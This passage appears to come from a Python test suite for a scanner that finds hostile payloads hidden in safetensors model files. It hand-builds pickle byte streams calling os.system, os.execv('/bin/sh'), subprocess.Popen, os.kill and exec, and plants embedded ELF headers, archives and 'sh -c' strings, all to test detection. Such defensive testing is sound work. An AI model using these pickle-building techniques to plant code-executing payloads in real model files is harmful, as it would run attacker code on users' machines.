        ),
    ]
    for label, mod, sym, arg_bytes in legal_tail_cases:
        data = (
            b"\x80\x04"
            + p4_str(mod)
            + p4_str(sym)
            + b"\x93"
            + arg_bytes
            + b"R0"
            + p4_str("os")
            + p4_str("system")
            + b"\x93"
            + p4_str("echo")
            + b"\x85R."
        )
        res = inspect(make(root, f"legal-tail-{label}", "U8", [len(data)], data))
        if "safetensors-payload-pickle" not in rules(res):
            legal_tail_ok = False
    check("valid callable signatures allow later dangerous tail", legal_tail_ok)
    global_args_ok = True

    def p4_global(mod, sym):
        return p4_str(mod) + p4_str(sym) + b"\x93"

    global_arg_cases = [
        (
            "kill-signal",
            b"\x80\x04"
            + p4_global("os", "kill")
            + i_op
            + p4_global("signal", "SIGKILL")
            + b"\x86R.",
        ),
        (
            "execv-argv",
            b"\x80\x04"
            + p4_global("os", "execv")
            + p4_str("/bin/sh")
            + p4_global("sys", "argv")
            + b"\x86R.",
        ),
        (
            "exec-this",
            b"\x80\x04" + p4_global("builtins", "exec") + p4_global("this", "s") + b"\x85R.",
        ),
        (
            "len-os-sep-tail",
            b"\x80\x04"
            + p4_global("builtins", "len")
            + p4_global("os", "sep")
            + b"\x85R0"
            + p4_global("os", "system")
            + p4_str("echo")
            + b"\x85R.",
        ),
    ]
    for label, data in global_arg_cases:
        res = inspect(make(root, f"global-arg-{label}", "U8", [len(data)], data))
        if "safetensors-payload-pickle" not in rules(res):
            global_args_ok = False
    check("GLOBAL argument values remain valid for typed callables", global_args_ok)
    for mod, sym, arg_bytes, tuple_op in more_good:
        data = p4_call_bytes(mod, sym, arg_bytes, tuple_op)
        res = inspect(make(root, f"more-good-{mod}-{sym}", "U8", [len(data)], data))
        check(
            f"production legal dangerous {mod}.{sym} is critical",
            "safetensors-payload-pickle" in rules(res),
        )
    len_tail = (
        b"\x80\x04"
        + p4_str("builtins")
        + p4_str("len")
        + b"\x93)R0"
        + p4_str("os")
        + p4_str("system")
        + b"\x93"
        + p4_str("echo")
        + b"\x85R."
    )
    len_tail_res = inspect(make(root, "len-tail-prod", "U8", [len(len_tail)], len_tail))
    check(
        "production impossible builtins.len blocks later dangerous tail",
        "safetensors-payload-serialized" in rules(len_tail_res)
        and "safetensors-payload-pickle" not in rules(len_tail_res),
    )

    # Sampled lane endpoint context accepts valid boundary-independent/boundary-dependent matches.
    lane_pos = bytearray(4 * 20000)
    lane_plan2 = wp._partial_plan(
        [{"name": "w", "dtype": "F32", "shape": [20000], "start": 0, "end": len(lane_pos)}],
        4096,
    )
    head_end2 = lane_plan2[0][1][0][1]
    mid_end2 = lane_plan2[0][1][1][1]
    for j, ch in enumerate(b"os.system("):
        lane_pos[head_end2 - 4 * len(b"os.system(") + 4 * j] = ch
    lane_pos[head_end2] = ord("x")
    for j, ch in enumerate(b"sh -c"):
        lane_pos[mid_end2 - 4 * len(b"sh -c") + 4 * j] = ch
    lane_pos[mid_end2] = ord(" ")
    lane_pos_full = inspect(make(root, "w", "F32", [20000], bytes(lane_pos)))
    with budget_env("4096"):
        lane_pos_res = inspect(make(root, "w", "F32", [20000], bytes(lane_pos)))
    check(
        "sampled lane endpoint context keeps valid script matches",
        script_only(lane_pos_full) == script_only(lane_pos_res)
        and len(script_only(lane_pos_full)) >= 2,
    )

    # Pending lane candidates commit detector limits when carry evicts them.
    long_p0 = b"cos\nsystem\n(S'" + b"a" * 41000 + b"'\ntR."
    long_p0_lane = bytearray(4 * (len(long_p0) + 16))
    for idx, ch in enumerate(long_p0):
        long_p0_lane[4 * idx] = ch
    long_p0_res = inspect(
        make(root, "lane-p0-evict", "F32", [len(long_p0_lane) // 4], bytes(long_p0_lane))
    )
    check(
        "evicted protocol-0 lane candidate records truncation limit",
        "pickle input truncated" in long_p0_res["detector_limits"]
        and "safetensors-payload-pickle" not in rules(long_p0_res),
    )
    long_elf = bytearray(64)
    long_elf[0:7] = b"\x7fELF\x02\x01\x01"
    struct.pack_into("<HHI", long_elf, 16, 2, 0x3E, 1)
    struct.pack_into("<Q", long_elf, 32, 60000)
    struct.pack_into("<HHH", long_elf, 52, 64, 56, 1)
    long_elf_lane = bytearray(4 * 60100)
    for idx, ch in enumerate(long_elf):
        long_elf_lane[4 * idx] = ch
    long_elf_res = inspect(
        make(root, "lane-elf-evict", "F32", [len(long_elf_lane) // 4], bytes(long_elf_lane))
    )
    check(
        "evicted lane ELF records validation window limit",
        "ELF validation window truncated" in long_elf_res["detector_limits"]
        and "safetensors-payload-executable" not in rules(long_elf_res),
    )

    # Two long ELFs each retry independently without global-limit dedupe interference.
    two_elf_lane = bytearray(4 * 30000)
    elf_hdr = bytearray(64)
    elf_hdr[0:7] = b"\x7fELF\x02\x01\x01"
    struct.pack_into("<HHI", elf_hdr, 16, 2, 0x3E, 1)
    struct.pack_into("<Q", elf_hdr, 32, 6000)
    struct.pack_into("<HHH", elf_hdr, 52, 64, 56, 1)
    for base_idx in (3000, 15000):
        for idx, ch in enumerate(elf_hdr):
            two_elf_lane[4 * (base_idx + idx)] = ch
    two_elf_res = inspect(
        make(root, "lane-two-long-elfs", "F32", [len(two_elf_lane) // 4], bytes(two_elf_lane))
    )
    two_elf_count = sum(
        1 for f in two_elf_res["findings"] if f["rule"] == "safetensors-payload-executable"
    )
    check(
        "two incomplete lane ELFs retry independently",
        two_elf_count >= 2,
    )

    # Mutable list aliasing: memoized and duplicated lists reflect later mutations.
    list_memo_ops = [
        op("PROTO", 4, 0),
        op("SHORT_BINUNICODE", "os"),
        op("SHORT_BINUNICODE", "execv"),
        op("STACK_GLOBAL"),
        op("SHORT_BINUNICODE", "s"),
        op("EMPTY_LIST"),
        op("BINPUT", 0),
        op("SHORT_BINUNICODE", "a"),
        op("APPEND"),
        op("POP"),
        op("BINGET", 0),
        op("TUPLE2"),
        op("REDUCE"),
        op("STOP"),
    ]
    hc_m, dng_m, val_m, _ev = _pickle_analysis(list_memo_ops)
    list_dup_ops = [
        op("PROTO", 4, 0),
        op("SHORT_BINUNICODE", "os"),
        op("SHORT_BINUNICODE", "execv"),
        op("STACK_GLOBAL"),
        op("SHORT_BINUNICODE", "s"),
        op("EMPTY_LIST"),
        op("DUP"),
        op("SHORT_BINUNICODE", "a"),
        op("APPEND"),
        op("POP"),
        op("TUPLE2"),
        op("REDUCE"),
        op("STOP"),
    ]
    hc_d, dng_d, val_d, _ev = _pickle_analysis(list_dup_ops)
    check(
        "memoized and duplicated list mutations resolve nonempty sequence",
        hc_m and dng_m and val_m and hc_d and dng_d and val_d,
    )

    # Production type-invalid calls with correct arity block unreachable tails.
    len_none_tail = (
        b"\x80\x04"
        + p4_str("builtins")
        + p4_str("len")
        + b"\x93N\x85R0"
        + p4_str("os")
        + p4_str("system")
        + b"\x93"
        + p4_str("echo")
        + b"\x85R."
    )
    eval_none_tail = (
        b"\x80\x04"
        + p4_str("builtins")
        + p4_str("eval")
        + b"\x93N\x85R0"
        + p4_str("os")
        + p4_str("system")
        + b"\x93"
        + p4_str("echo")
        + b"\x85R."
    )
    execve_none_vec = (
        b"\x80\x04"
        + p4_str("os")
        + p4_str("execve")
        + b"\x93"
        + s_op
        + b"N\x85}"
        + b"\x87R0"
        + p4_str("os")
        + p4_str("system")
        + b"\x93"
        + p4_str("echo")
        + b"\x85R."
    )
    spawnl_two_tail = (
        b"\x80\x04"
        + p4_str("os")
        + p4_str("spawnl")
        + b"\x93"
        + i_op
        + s_op
        + b"\x86R0"
        + p4_str("os")
        + p4_str("system")
        + b"\x93"
        + p4_str("echo")
        + b"\x85R."
    )
    for label, data in (
        ("len-none", len_none_tail),
        ("eval-none", eval_none_tail),
        ("execve-none-vec", execve_none_vec),
        ("spawnl-two", spawnl_two_tail),
    ):
        res = inspect(make(root, f"type-tail-{label}", "U8", [len(data)], data))
        check(
            f"production type-invalid {label} blocks dangerous tail",
            "safetensors-payload-serialized" in rules(res)
            and "safetensors-payload-pickle" not in rules(res),
        )

    # Last selected sparse extent ending before tensor end keeps physical context.
    sparse_last = bytearray(4 * 20000)
    for j, ch in enumerate(b"sh -c"):
        sparse_last[4 * (507 + j)] = ch
    sparse_last[4 * 512] = ord("x")
    sparse_last_path = make(root, "sparse-last-extent", "F32", [20000], bytes(sparse_last))
    slh, sli = read_safetensors(sparse_last_path)
    sl_base = sparse_last_path.stat().st_size - len(sparse_last)
    real_sl = wp._allocated_ranges
    try:
        wp._allocated_ranges = lambda fh, start, size, pb=sl_base: ([(pb, pb + 2048)], "ok")
        with budget_env("100000"):
            sparse_last_res = inspect_safetensors_payload(sparse_last_path, slh, sli)
    finally:
        wp._allocated_ranges = real_sl
    check(
        "last selected sparse extent keeps physical endpoint context",
        "safetensors-payload-script" not in rules(sparse_last_res),
    )

    # Semantic pickle rejection and conclusive decoder failures are charged once in lanes.
    sem_lane = bytearray(4 * 20000)
    for idx, ch in enumerate(b"\x80\x040"):
        sem_lane[4 * idx] = ch
    real_cls2 = wp._classify_pickle_detail
    sem_calls = {"n": 0}

    def counting_cls2(*args, **kwargs):
        sem_calls["n"] += 1
        return real_cls2(*args, **kwargs)

    try:
        wp._classify_pickle_detail = counting_cls2
        sem_res = inspect(make(root, "lane-semantic-reject", "F32", [20000], bytes(sem_lane)))
    finally:
        wp._classify_pickle_detail = real_cls2
    bad_gz_lane = bytearray(4 * 20000)
    bad_gz_bytes = b"\x1f\x8b\x08\x00\x00\x00\x00\x00\x00\x03\xff\xff\xff\xff\xff\xff"
    for idx, ch in enumerate(bad_gz_bytes):
        bad_gz_lane[4 * idx] = ch
    real_gz2 = wp._validate_gzip
    gz_calls2 = {"n": 0}

    def counting_gz2(*args, **kwargs):
        gz_calls2["n"] += 1
        return real_gz2(*args, **kwargs)

    try:
        wp._validate_gzip = counting_gz2
        bad_gz_res = inspect(make(root, "lane-bad-gzip", "F32", [20000], bytes(bad_gz_lane)))
    finally:
        wp._validate_gzip = real_gz2
    bad_xz_lane = bytearray(4 * 20000)
    bad_xz_bytes = b"\xfd7zXZ\x00\x00\x01" + struct.pack("<I", 0)
    for idx, ch in enumerate(bad_xz_bytes):
        bad_xz_lane[4 * idx] = ch
    real_xz2 = wp._validate_xz
    xz_calls2 = {"n": 0}

    def counting_xz2(*args, **kwargs):
        xz_calls2["n"] += 1
        return real_xz2(*args, **kwargs)

    try:
        wp._validate_xz = counting_xz2
        bad_xz_res = inspect(make(root, "lane-bad-xz", "F32", [20000], bytes(bad_xz_lane)))
    finally:
        wp._validate_xz = real_xz2
    check(
        "semantic pickle rejection and bad gzip/xz charged once in lanes",
        sem_calls["n"] == 1
        and "pickle input truncated" not in sem_res["detector_limits"]
        and gz_calls2["n"] == 1
        and xz_calls2["n"] == 1,
    )

    # Output-limited gzip is terminal and reported once; incomplete final gzip emits no archive.
    gz_big = gzip.compress(b"a" * 70000)
    gz_big_lane = bytearray(4 * 20000)
    for idx, ch in enumerate(gz_big):
        gz_big_lane[4 * idx] = ch
    gz_big_res = inspect(make(root, "lane-gzip-output-ceiling", "F32", [20000], bytes(gz_big_lane)))
    check(
        "gzip output ceiling is terminal and reported",
        "safetensors-payload-archive" in rules(gz_big_res)
        and "gzip output truncated" in gz_big_res["detector_limits"],
    )
    gz_short_lane = bytearray(4 * 100)
    for idx, ch in enumerate(b"\x1f\x8b\x08\x00"):
        gz_short_lane[4 * (96 + idx)] = ch
    gz_short_res = inspect(make(root, "lane-gzip-short-final", "F32", [100], bytes(gz_short_lane)))
    gz_cut = gzip.compress(b"a" * 100)[:-8]
    gz_cut_lane = bytearray(4 * len(gz_cut))
    for idx, ch in enumerate(gz_cut):
        gz_cut_lane[4 * idx] = ch
    gz_cut_res = inspect(
        make(root, "lane-gzip-cut-final", "F32", [len(gz_cut)], bytes(gz_cut_lane))
    )
    check(
        "incomplete final gzip records input limit without archive finding",
        "gzip input truncated" in gz_short_res["detector_limits"]
        and "safetensors-payload-archive" not in rules(gz_short_res)
        and "gzip input truncated" in gz_cut_res["detector_limits"]
        and "safetensors-payload-archive" not in rules(gz_cut_res),
    )

    # Protocol-0 INST split before STOP is critical; final incomplete text keeps medium evidence.
    inst_p0 = b"(S'echo'\nisubprocess\nPopen\n"
    inst_lane = bytearray(4 * 8193)
    inst_start = 8192 - len(inst_p0)
    for j, ch in enumerate(inst_p0):
        inst_lane[4 * (inst_start + j)] = ch
    inst_lane[4 * 8192] = ord(".")
    inst_lane_res = inspect(
        make(root, "lane-inst-split-stop", "F32", [len(inst_lane) // 4], bytes(inst_lane))
    )
    final_inc = b"cos\nsystem\n(S'echo'\ntR"
    final_lane = bytearray(4 * len(final_inc))
    for idx, ch in enumerate(final_inc):
        final_lane[4 * idx] = ch
    final_inc_res = inspect(
        make(root, "lane-final-incomplete-text", "F32", [len(final_inc)], bytes(final_lane))
    )
    check(
        "split INST reaches critical; final incomplete text keeps medium and limit",
        "safetensors-payload-pickle" in rules(inst_lane_res)
        and "safetensors-payload-serialized" in rules(final_inc_res)
        and "safetensors-payload-pickle" not in rules(final_inc_res)
        and "pickle input truncated" in final_inc_res["detector_limits"],
    )

    # Outer data-only pickle spanning a lane boundary owns embedded signature in first window.
    import pickle as _pickle2

    outer_span = _pickle2.dumps({"a": inner_bin, "pad": "p" * 300}, protocol=4)
    outer_lane = bytearray(4 * (8000 + len(outer_span) + 16))
    for idx, ch in enumerate(outer_span):
        outer_lane[4 * (8000 + idx)] = ch
    outer_lane_res = inspect(
        make(root, "lane-outer-span-ownership", "F32", [len(outer_lane) // 4], bytes(outer_lane))
    )
    check(
        "outer data-only pickle spanning lane boundary suppresses embedded signature",
        "safetensors-payload-pickle" not in rules(outer_lane_res),
    )

    # Production unreachable tails for new semantic cases; valid fd truncate is critical.
    abs_none_tail = (
        b"\x80\x04"
        + p4_str("builtins")
        + p4_str("abs")
        + b"\x93N\x85R0"
        + p4_str("os")
        + p4_str("system")
        + b"\x93"
        + p4_str("echo")
        + b"\x85R."
    )
    execle_short_tail = (
        b"\x80\x04"
        + p4_str("os")
        + p4_str("execle")
        + b"\x93"
        + s_op
        + b"}\x86R0"
        + p4_str("os")
        + p4_str("system")
        + b"\x93"
        + p4_str("echo")
        + b"\x85R."
    )
    spawnle_short_tail = (
        b"\x80\x04"
        + p4_str("os")
        + p4_str("spawnle")
        + b"\x93"
        + i_op
        + s_op
        + b"}\x87R0"
        + p4_str("os")
        + p4_str("system")
        + b"\x93"
        + p4_str("echo")
        + b"\x85R."
    )
    spawnl_none_tail = (
        b"\x80\x04"
        + p4_str("os")
        + p4_str("spawnl")
        + b"\x93"
        + i_op
        + s_op
        + b"N\x87R0"
        + p4_str("os")
        + p4_str("system")
        + b"\x93"
        + p4_str("echo")
        + b"\x85R."
    )
    for label, data in (
        ("abs-none", abs_none_tail),
        ("execle-short", execle_short_tail),
        ("spawnle-short", spawnle_short_tail),
        ("spawnl-none", spawnl_none_tail),
    ):
        res = inspect(make(root, f"tail32-{label}", "U8", [len(data)], data))
        check(
            f"production {label} blocks dangerous tail",
            "safetensors-payload-serialized" in rules(res)
            and "safetensors-payload-pickle" not in rules(res),
        )
    trunc_fd = b"\x80\x04" + p4_str("os") + p4_str("truncate") + b"\x93" + i_op + i_op + b"\x86R."
    trunc_fd_res = inspect(make(root, "truncate-fd", "U8", [len(trunc_fd)], trunc_fd))
    check(
        "production os.truncate integer fd is critical",
        "safetensors-payload-pickle" in rules(trunc_fd_res),
    )

    # Unsupported extent maps never claim complete coverage.
    real_ranges2 = wp._allocated_ranges
    try:
        wp._allocated_ranges = lambda fh, start, size: (None, "unsupported")
        unsup = inspect_safetensors_payload(sample_path, hs, infos)
    finally:
        wp._allocated_ranges = real_ranges2
    check(
        "unsupported extent map prevents complete/manifest",
        not unsup["complete"]
        and unsup["manifest"] is None
        and "extent map unsupported" in unsup["detector_limits"],
    )

sys.exit(1 if fail else 0)
